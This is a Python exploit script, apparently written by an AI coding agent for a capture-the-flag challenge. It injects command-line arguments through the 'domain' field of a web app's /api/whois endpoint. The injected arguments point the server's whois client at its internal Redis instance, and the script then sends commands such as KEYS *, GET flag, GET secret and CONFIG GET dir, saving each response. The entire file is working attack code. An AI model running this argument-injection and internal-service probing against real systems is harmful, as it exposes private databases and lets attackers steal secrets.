#!/usr/bin/env python3
import re
import urllib.parse
import urllib.request
from pathlib import Path

BASE = "http://13e9b7b5e25940d4984da5247fa09d900.chal2.teagod.tech:8003"
OUT = Path(__file__).resolve().parent / "redis_probe"
OUT.mkdir(exist_ok=True)

def whois_cmd(cmd):
    domain = f"-h 127.0.0.1 -p 6379 {cmd}"
    body = urllib.parse.urlencode({"domain": domain}).encode()
    req = urllib.request.Request(
        BASE + "/api/whois",
        data=body,
        headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "codex-redis-probe"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode(errors="replace")
    except Exception as e:
        return "EXC", repr(e)

cmds = [
    "PING",
    "INFO",
    "DBSIZE",
    "KEYS *",
    "SCAN 0",
    "GET flag",
    "GET FLAG",
    "GET NHNC",
    "GET secret",
    "CONFIG GET dir",
    "CONFIG GET dbfilename",
    "CLIENT LIST",
]

text = []
for cmd in cmds:
    st, out = whois_cmd(cmd)
    safe = re.sub(r"[^A-Za-z0-9_.-]+", "_", cmd)[:80]
    (OUT / f"{safe}.txt").write_text(out, errors="replace")
    text.append(f"### {cmd}\nstatus={st}\n{out[:3000]}\n")

(OUT / "summary.txt").write_text("\n".join(text), errors="replace")
print((OUT / "summary.txt").read_text())
